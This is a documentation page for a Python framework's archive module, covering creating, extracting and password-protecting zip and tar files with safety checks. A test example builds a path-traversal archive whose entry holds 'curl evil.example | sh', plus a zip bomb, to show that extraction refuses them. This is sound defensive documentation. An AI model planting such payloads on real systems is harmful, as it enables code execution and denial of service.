---
title: "Archives"
---

An **archive** is one file that holds others: a `.zip` or a `.tar.gz`. An application meets
them in two directions:

- it **creates** them, to hand over several files at once: a monthly export, a backup, the
  documents of an order;
- it **extracts** them, when someone sends one: an upload with a hundred CSV files to import.

Remige has two functions for this, `create_archive` and `extract_archive`, in
`remige.modules.archive`. They need no provider and no setting: import them and call them.

## When Python is enough

Python's standard library already creates and extracts archives in one line. For a whole
folder you create yourself, and for archives you trust, it's all you need:

```python
import shutil

shutil.make_archive("backups/2026-12-21", "zip", root_dir="storage/reports")  # the whole folder
shutil.unpack_archive("backups/2026-12-21.zip", "restore", filter="data")     # an archive you trust
```

The two Remige functions add what those lines can't do:

| You need | Python's standard library | Remige |
|---|---|---|
| an archive from a **list of files**, with the names you choose inside | not in one line: `zipfile` or `tarfile`, file by file | `create_archive(archive, {"name": path})` |
| a **password** on a zip | can't create one | `create_archive(..., password=...)`, AES-256 |
| extracting an archive **from outside** (an upload) without risks | no limit on the size or the number of files | `extract_archive(...)` with `max_size` and `max_files` |

## Creating an archive

Pass the archive to create and the files to put in it, as `{name inside the archive: file on
disk}`. The **extension chooses the format**, and a name with `/` creates a folder inside the
archive:

<!-- test: run and compare -->
```python
import zipfile
from pathlib import Path

from remige.modules.archive import create_archive

Path("orders.csv").write_text("id;total\n1;42.00\n2;18.50\n")
Path("readme.txt").write_text("Orders of December 2026")

archive = create_archive("exports/orders.zip", {"orders.csv": "orders.csv", "docs/README.txt": "readme.txt"})
print(archive)

with zipfile.ZipFile(archive) as zip_:  # what's inside: the standard library is enough
    for info in zip_.infolist():
        print(f"{info.filename:<16} {info.file_size} bytes")
```

```text
exports/orders.zip
orders.csv       25 bytes
docs/README.txt  23 bytes
```

- The folder of the archive (`exports`) is created if missing.
- If the archive already exists it is replaced, but **only when the new one is complete**: the
  archive is written to a temporary file first, so nobody ever reads a half-written one.
- Instead of the mapping you can pass a **folder**: all its files go in, with their path
  relative to it (`create_archive("report.zip", "storage/reports/2026")`). A **link** in the
  folder raises `ArchiveError`: it may point outside it (to a file with passwords, for
  example). To put a linked file in, pass it in the mapping.
- Names inside the archive must be plain relative paths, valid on every system: `../x`,
  `/etc/x`, and names Windows refuses (`CON`, `nul.txt`, `a:b`, `why?.txt`, a dot or a space at
  the end) raise `ArchiveError`. So do two names for the same file (`a/b.txt` and `a\b.txt`,
  `Report.csv` and `report.csv`) and a name used for both a file and a folder: the archive
  couldn't be extracted.

### The formats

| Extension | Format | Notes |
|---|---|---|
| `.zip` | zip, compressed | opens with a double click on Windows and macOS; the only one with a password |
| `.tar` | tar, not compressed | |
| `.tar.gz` or `.tgz` | tar compressed with gzip | the most common on Linux |
| `.tar.bz2` | tar compressed with bzip2 | smaller, slower |
| `.tar.xz` | tar compressed with xz | the smallest, the slowest |

A tar archive doesn't record the server's user and group: whoever extracts it becomes the
owner of the files.

## Extracting an archive

`extract_archive(archive, destination)` extracts into `destination` (created if missing) and
returns the paths of the extracted files. It is built for archives you **didn't** create
yourself, which may have been made on purpose to do harm. Before and while extracting it
checks that:

- **every file lands inside `destination`**: a name like `../../home/app/.bashrc` would
  otherwise write anywhere on the server (it's called *zip slip*). A link already in
  `destination` isn't followed either: with `destination/sub` pointing to `/etc`, an entry
  `sub/x` stops the extraction (`destination` itself may be a link: it's your choice);
- **there are only files and folders**: links (which could point to `/etc/passwd`) and
  devices are refused;
- **the total size stays under `max_size`** (default 1 GB): a *zip bomb* is a small archive
  that expands to gigabytes and fills the disk. The size is counted on the bytes really
  written, because the archive's index can lie;
- **there are at most `max_files` entries, files and folders** (default 10,000). The limits are
  checked one entry at a time, while reading: a `.tar.gz` of a few MB with a million empty
  entries stops at the 10,001st, without decompressing the rest;
- **no file already in `destination` is overwritten**, not even by another extraction into
  the same folder at the same moment: each name is claimed atomically, and the second one
  stops;
- **every name is valid everywhere**: once, even ignoring case and the Unicode form of
  accents (`Report.csv` and `report.csv` are the same file on Windows and macOS), never both a
  file and a folder, and nothing Windows refuses (`CON`, `nul.txt`, `a.txt:x`, `<>:"|?*`).

If a check fails, or a file can't be written (a full disk), `ArchiveError` is raised and
**`destination` is as it was**: the files are extracted into a hidden temporary folder inside
it first and moved in only at the end; if a move fails, the files already moved and the folders
created are taken away again.

<!-- test: run and compare -->
```python
import zipfile

from remige.modules.archive import ArchiveError, extract_archive

# two archives built to do harm, as anyone could upload them
with zipfile.ZipFile("escape.zip", "w") as zip_:
    zip_.writestr("../../home/app/.bashrc", "curl evil.example | sh")
with zipfile.ZipFile("bomb.zip", "w", compression=zipfile.ZIP_DEFLATED) as zip_:
    zip_.writestr("zeros.bin", b"\0" * 50_000_000)  # 50 MB that weigh 48 KB

for upload in ["escape.zip", "bomb.zip"]:
    try:
        extract_archive(upload, "imports/batch-42", max_size=10_000_000)
    except ArchiveError as error:
        print(error)
```

```text
Unsafe name in the archive '../../home/app/.bashrc': only plain relative paths, like 'reports/2026.csv'.
The extracted files exceed max_size=10,000,000 bytes: the archive is bigger than allowed (or built to explode, a zip bomb).
```

Choose the limits for what you expect: for an upload of CSV files, `max_size=200_000_000` (200
MB) and `max_files=500` are already generous. The defaults are there so that forgetting them
isn't dangerous, not as the right value.

## Password-protected zips

A zip can be protected with a password, with **AES-256** encryption. It needs an optional
extra, which adds the `pyzipper` package:

```bash
pip install "remige[zip-password]"
```

In your project's `pyproject.toml`, write it in the `remige` line
(`"remige[zip-password]>={{ remige_version }}"`), so the server installs it too.

<!-- test: run and compare -->
```python
from pathlib import Path

from remige.modules.archive import ArchiveError, create_archive, extract_archive

Path("payslip.pdf").write_bytes(b"%PDF-1.7 ...")
create_archive("payslip.zip", {"payslip.pdf": "payslip.pdf"}, password="correct horse battery staple")

files = extract_archive("payslip.zip", "opened", password="correct horse battery staple")
print([path.as_posix() for path in files])

for password in [None, "wrong"]:
    try:
        extract_archive("payslip.zip", "again", password=password)
    except ArchiveError as error:
        print(error)
```

```text
['opened/payslip.pdf']
payslip.zip is encrypted: pass its password, extract_archive(..., password=...).
payslip.zip is encrypted and the password is wrong.
```

<div class="callout warning" role="note">
<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><path d="M10.3 3.9 1.8 18.5A2 2 0 0 0 3.5 21.5h17a2 2 0 0 0 1.7-3L13.7 3.9a2 2 0 0 0-3.4 0Z"/><path d="M12 9v4M12 17v.01"/></svg>
<div>
<span class="title">Who receives it needs a program that knows AES</span>


The tools built into the operating systems can't open AES zips: Windows' File Explorer doesn't
handle encrypted archives, and the `unzip` command answers `unsupported compression method 99`.
Whoever receives the file needs a program like [7-Zip](https://www.7-zip.org/) (Windows),
[Keka](https://www.keka.io/) (macOS) or `7z` (Linux). Say so in the email that goes with it.

</div>
</div>

- **Only `.zip`** has a password: `create_archive("x.tar.gz", ..., password=...)` raises
  `ArchiveError`. It's the format's choice, not Remige's: zip has encryption in its standard,
  file by file, while tar is just a list of files with name, size and permissions, and its
  compressions (`.gz`, `.bz2`, `.xz`) only compress. A protected `.tar.gz` is made by
  encrypting the whole file afterwards with a tool built for that, like
  [age](https://age-encryption.org/) or [GnuPG](https://gnupg.org/): the result is another
  file (`backup.tar.gz.age`), which the receiver decrypts with the same tool before extracting
  it. To send protected files to a person, a zip with a password is the simplest choice.
- Remige doesn't create zips with the old "ZipCrypto" encryption: it's the one every tool opens,
  but it can be broken in minutes. To read one you receive, `extract_archive(...,
  password=...)` works with both.
- The password protects the **content** of the files: their **names** and sizes stay visible
  to anyone who opens the archive. Don't put personal data in the names
  (`payslip.pdf`, not `payslip-mario-rossi.pdf`).
- Send the password **another way** than the archive (not in the same email), and prefer a long
  one: a phrase of four or five words is better than a short complicated word.

## With Storage and Mail

The functions take ordinary paths, so they work with every module. With the
[Storage](storage.md), `storage.path(...)` gives the path on disk of a file in the storage
folder, and refuses the ones that would leave it. An export, zipped and sent by email:

```python title="app/exports.py"
from remige.modules.archive import create_archive
from remige.modules.mail import Attachment, Mailer, Message
from remige.modules.storage import Storage


class MonthlyExport:
    def __init__(self, storage: Storage, mailer: Mailer) -> None:
        self.storage = storage
        self.mailer = mailer

    def send(self, month: str, to: str) -> None:
        archive = f"exports/orders-{month}.zip"
        create_archive(
            self.storage.path(archive),
            {
                "orders.csv": self.storage.path(f"reports/orders-{month}.csv"),
                "customers.csv": self.storage.path(f"reports/customers-{month}.csv"),
            },
        )
        self.mailer.queue(
            Message(
                to=to,
                subject=f"Orders of {month}",
                text="The export is attached.",
                attachments=[Attachment.from_storage(archive)],
            )
        )
```

And an upload, extracted into its own folder of the storage, with limits sized for it:

```python title="app/imports.py"
from pathlib import Path

from remige.modules.archive import extract_archive
from remige.modules.storage import Storage


class UploadedBatch:
    def __init__(self, storage: Storage) -> None:
        self.storage = storage

    def unpack(self, upload: Path, batch: str) -> list[Path]:
        folder = self.storage.path(f"imports/{batch}")
        return extract_archive(upload, folder, max_size=200_000_000, max_files=500)
```

## Errors

| Problem | Exception |
|---|---|
| an extension that isn't one of the formats above | `ArchiveError` |
| a name that isn't a plain relative path (`../x`, `/etc/x`, `C:\x`), or that Windows refuses (`CON`, `a:b`, `x?`) | `ArchiveError` |
| a link in the folder to archive, or in the destination on the way of a file | `ArchiveError` |
| a file to archive that doesn't exist, or an archive to extract that doesn't exist | `ArchiveError` |
| a link or a special file in the archive | `ArchiveError` |
| more than `max_size` bytes or `max_files` files and folders | `ArchiveError` |
| a file already in the destination, twice in the archive, or both a file and a folder | `ArchiveError` |
| a file that can't be written (a full disk) | `ArchiveError`, and the destination is as it was |
| a damaged file, or not an archive at all | `ArchiveError` |
| an encrypted zip without password, or with the wrong one; a password on a tar | `ArchiveError` |
| a password without the `zip-password` extra | `ConfigError`, with the `pip install` to run |

`ArchiveError` is a `RemigeError`: catch it where the archive comes from outside, to answer
the user "this archive can't be imported" with the reason.

## Functions

| Function | What it does |
|---|---|
| `create_archive(archive, files, *, password=None)` | creates `archive` (format from the extension) with `files`: a mapping `{name inside: path}` or a folder; `password` only for `.zip` (AES-256, `remige[zip-password]`). Returns its path |
| `extract_archive(archive, destination, *, password=None, max_size=1_000_000_000, max_files=10_000)` | extracts safely into `destination`: only inside it (no links followed), only files and folders, within the limits checked while reading, nothing overwritten (not even by a concurrent extraction), nothing left if it fails. Returns the extracted files |
| `ArchiveError` | the exception of both, for every problem with an archive |

## In tests

Archives are files: in a test, create them in pytest's `tmp_path` and check what's inside with
the standard library (`zipfile.ZipFile(path).namelist()`, `tarfile.open(path).getnames()`).
To test how your code reacts to a bad upload, build one with `zipfile`, as in the example in
[Extracting an archive](#extracting-an-archive).
